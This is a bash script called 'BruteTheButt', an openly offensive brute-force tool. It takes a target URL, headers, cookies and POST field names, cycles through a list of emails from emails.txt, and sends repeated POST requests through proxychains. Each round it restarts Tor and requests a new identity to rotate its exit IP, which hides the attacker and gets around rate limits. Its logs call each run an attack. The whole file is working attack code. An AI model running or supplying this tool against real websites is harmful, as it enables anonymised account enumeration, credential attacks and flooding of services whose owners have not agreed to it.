#!/bin/bash

# Generate timestamp with desired format
TIMESTAMP=$(date +"%Y_%m_%d-%I:%M:%S_%p")

# Define log folder and file
LOG_DIR="/root/selftoolslogs/BruteTheButt"
mkdir -p "$LOG_DIR"   # Create directory if missing

LOG_FILE="$LOG_DIR/BruteTheButt-log_$TIMESTAMP.txt"

# Define log file with timestamp
echo "===== BruteTheButt Attack Log Started at $(date '+%Y_%m_%d | %I:%M:%S_%p') =====" > "$LOG_FILE"

# Prompt header of BruteTheButt
echo "==========================================================="
echo ""
echo "     ###### ######## ######  ##    ## ######## ########   "
echo "     ##   ##   ##    ##   ## ##    ##    ##       ##      "
echo "     ## ##**   ##    ## ##** ##    ##    ##       ##      "
echo "     ##   ##   ##    ##   ## ##    ##    ##       ##      "
echo "     ######    ##    ######  *######*    ##       ##      "
echo ""
echo "==========================================================="
echo ""

# Declare an array to store parameters
PARA=()
IP=""
CYAN=$'\033[0;36m'
LITGREEN=$'\033[1;92m'
LITBLUE=$'\033[1;34m'
YELLOW=$'\033[1;33m'
YELLOWNB=$'\033[0;33m'
RED=$'\033[1;31m'
NC=$'\033[0m'
WHITEB=$'\033[1;37m'

# Prompt for the target URL
read -p "Enter target URL : " TARGET
echo ""

# Validate target URL format
if [[ ! $TARGET =~ ^https?:// ]]; then
    echo "[X] Invalid URL format. Please include http:// or https://"
    exit 1
else
    echo "[*] Valid URL Format Entered : $TARGET" >> "$LOG_FILE"
fi

while true; do
    # Prompt for is header needed
    read -p "Is header needed? [y/n] : " HCHOICE
    echo ""

    case "$HCHOICE" in
        y|Y)
            while true; do
    	        read -p "Enter number of header : " HEADER
    	        echo ""

    	        if [[ "$HEADER" =~ ^[0-9]+$ ]] && (( HEADER >= 1 && HEADER <= 10 )); then
            	    break
    	        else
            	    echo "Invalid input! Please enter a number between 1 and 10."
    	        fi
            done

            for q in $(seq 1 $HEADER); do
                while true; do
                    #Ask Header Number
                    read -p "Enter Header $q : " HLINE
                    if [[ -n "$HLINE" ]]; then
                        PARA+=("-H" "$HLINE")
                        break
                    else
                        echo "[X] Header cannot be empty. Please try again."
                    fi
                done
            done
            break
            ;;
        n|N)
            break
            ;;
        *)
            echo -e "[X] Invalid header choice, please type y or n.\n"
            ;;
    esac
done

while true; do
    # Prompt for is cookies needed
    echo ""
    read -p "Is cookies needed? [y/n] : " BCHOICE
    echo ""

    case "$BCHOICE" in
        y|Y)
            while true; do
                read -p "Enter Cookies: " BLINE
                if [[ -n "$BLINE" ]]; then
                    PARA+=("-b" "$BLINE")
                    break
                else
                    echo "[X] Cookies cannot be empty. Please try again."
                fi
            done
            break
            ;;
        n|N)
            break
            ;;
        *)
            echo -e "[X] Invalid cookies choice, please type y or n.\n"
            ;;
    esac
done

echo ""
# Ask if mandatory POST fields are needed
while true; do
    read -p "Do you want to add mandatory POST fields attribute? [y/n]: " MPOSTCHOICE
    case "$MPOSTCHOICE" in
        y|Y)
                while true; do
                echo ""
                read -p "Enter mandatory POST fields number : " MAND_FNUM

                if [[ "$MAND_FNUM" =~ ^[0-9]+$ ]] && (( MAND_FNUM >= 1 && MAND_FNUM <= 10 )); then
                    echo "[✓] MAND POST fields number : $MAND_FNUM" | tee -a "$LOG_FILE"
                    for r in $(seq 1 $MAND_FNUM); do
                        while true; do
                            #Ask ATTR Name
                            read -p "Enter POST attribute name : " MAND_FIELDS_ATTR
                            if [[ -n MAND_FIELDS_ATTR ]]; then
                                echo "[✓] MAND POST fields attribute : $MAND_FIELDS_ATTR" | tee -a "$LOG_FILE"
                                break
                            else
                                echo "[X] Field attribute name cannot be empty. Please try again."
                            fi
                        done
                    done
                    break
                else
                    echo "Invalid input! Please enter a number between 1 and 10."
                fi
            done
            break
            ;;
        n|N)
            MAND_FIELDS_ATTR=""  # leave empty if not needed
            echo "[✓] No mandatory POST fields will be sent." | tee -a "$LOG_FILE"
            break
            ;;
        *)
            echo "[X] Invalid choice, please type y or n."
            ;;
    esac
done


# Ask if extra POST fields are needed
while true; do
    read -p "Do you want to add extra POST fields? [y/n]: " POSTCHOICE
    case "$POSTCHOICE" in
        y|Y)
            read -p "Enter extra POST fields : " EXTRA_FIELDS
            echo "[✓] Extra POST fields set: $EXTRA_FIELDS" | tee -a "$LOG_FILE"
            break
            ;;
        n|N)
            EXTRA_FIELDS=""  # leave empty if not needed
            echo "[✓] No extra POST fields will be sent." | tee -a "$LOG_FILE"
            break
            ;;
        *)
            echo "[X] Invalid choice, please type y or n."
            ;;
    esac
done

echo ""
# Prompt for the request needed
read -p "Enter number of request : " REQUEST
echo ""

# Prompt for the batch needed
read -p "Enter number of batch to brute : " ROUNDS
echo ""

# Debug print (optional)
echo -e "\n${WHITEB}Final parameters:${NC}" | tee -a "$LOG_FILE"
for ((p=0; p<${#PARA[@]}; p+=2)); do
    echo -e "${LITBLUE}${PARA[$p]} ${PARA[$((p+1))]}${NC}" | tee -a "$LOG_FILE"
done


# Start attack loop
for i in $(seq 1 $ROUNDS); do
    echo -e "\n================================================================================================="
    echo -e "\n[+] [$(date '+%Y_%m_%d | %I:%M:%S_%p')] [Round $i] Restarting Tor service...\n" | tee -a "$LOG_FILE"
    sudo systemctl restart tor >> "$LOG_FILE" 2>&1
    #sudo systemctl status tor 2>&1 | tee -a "$LOG_FILE"
    sudo systemctl status tor 2>&1 | tee >(sed "s/^/${LITGREEN}/; s/$/${NC}/" > /dev/tty) >> "$LOG_FILE"
    sudo service tor reload >> "$LOG_FILE" 2>&1
    sleep 5

    echo ""
    echo "[+] [$(date '+%Y_%m_%d | %I:%M:%S_%p')] [Round $i] Requesting new Tor identity..." | tee -a "$LOG_FILE"
    echo -e "[+] [$(date '+%Y_%m_%d | %I:%M:%S_%p')] [Round $i] Sending SIGNAL NEWNYM to Tor...\n" | tee -a "$LOG_FILE"
    (
      echo "AUTHENTICATE \"tomdos\""
      echo "SIGNAL NEWNYM"
      echo "QUIT"
    ) | nc 127.0.0.1 9050 >> "$LOG_FILE" 2>&1
    sleep 5

   # Can use echo -e and put /n inside bouble quote to get new blank line also
   # -e refers that echo will interpret escape sequence like /n /t

    if IP=$(proxychains4 curl -s https://checkip.amazonaws.com) && [[ ! $IP =~ "<html>" ]]; then
        echo -e "\n${YELLOW}[✓] [Round $i] Got IP from checkip.amazonaws.com : $IP${NC}" | tee -a "$LOG_FILE"
    elif IP=$(proxychains4 curl -s https://icanhazip.com) && [[ ! $IP =~ "<html>" ]]; then
        echo -e "\n${YELLOW}[✓] [Round $i] Got IP from icanhazip.com : $IP${NC}" | tee -a "$LOG_FILE"
    elif IP=$(proxychains4 curl -s https://ifconfig.me) && [[ ! $IP =~ "<html>" ]]; then
        echo -e "\n${YELLOW}[✓] [Round $i] Got IP from ifconfig.me : $IP${NC}" | tee -a "$LOG_FILE"
    else
        echo -e "\n${RED}[X] [Round $i] Skipped due to IP retrieval failure${NC}" | tee -a "$LOG_FILE"
        IP="N/A"
        continue #skip current loop and start next round
    fi

   # Load email list from file
    if [[ -f "emails.txt" ]]; then
        mapfile -t EMAILS < emails.txt
        TOTAL_EMAILS=${#EMAILS[@]}
        echo "${YELLOW}[✓] Loaded ${#EMAILS[@]} emails from email.txt${NC}" | tee -a "$LOG_FILE"
    else
        echo "${RED}[X] emails.txt not found! Exiting...${NC}" | tee -a "$LOG_FILE"
        exit 1
    fi

    for (( j=0; j<$REQUEST; j++ )); do
        EMAIL_INDEX=$(( j % TOTAL_EMAILS ))   # wrap around if REQUEST > total emails
        EMAIL="${EMAILS[$EMAIL_INDEX]}"

        if [[ -n $MAND_FIELDS_ATTR ]] && [[ -n $EXTRA_FIELDS ]]; then
            POST_DATA="${MAND_FIELDS_ATTR}=${EMAIL}&${EXTRA_FIELDS}"
        elif [[ -n $MAND_FIELDS_ATTR ]] && [[ -z $EXTRA_FIELDS ]]; then
            POST_DATA="${MAND_FIELDS_ATTR}=${EMAIL}"
        else
            POST_DATA=""
        fi

        echo -e "\n${YELLOWNB}[+] [$(date '+%Y_%m_%d | %I:%M:%S_%p')] [Request $((j+1))] Starting brute attack on $TARGET...${NC}" | tee -a "$LOG_FILE"
        echo -e "\n${YELLOW}[+] POST DATA : ${POST_DATA}\n" | tee -a "$LOG_FILE"
        echo -e "[*] Trying email: $EMAIL" | tee -a "$LOG_FILE"

        if [[ -n $POST_DATA ]]; then
            proxychains4 curl -s -X POST "$TARGET" "${PARA[@]}" -d "${POST_DATA}" 2>&1 | tee -a "$LOG_FILE"
        elif [[ -z $POST_DATA ]]; then
            proxychains4 curl -s -X POST "$TARGET" "${PARA[@]}" 2>&1 | tee -a "$LOG_FILE"
        fi

  	echo -e "\n[✓] [$(date '+%Y_%m_%d | %I:%M:%S_%p')] Done and Waiting 10s before next round..." | tee -a "$LOG_FILE"
   	sleep 10
    done
done

echo -e "\n[✓] All simulated curl bruteforce rounds completed." | tee -a "$LOG_FILE"
echo "===== BruteTheButt Finished at $(date '+%Y_%m_%d | %I:%M:%S_%p') =====" | tee -a "$LOG_FILE"
echo "---------- File name already been saved as $LOG_FILE -----------" | tee -a "$LOG_FILE"
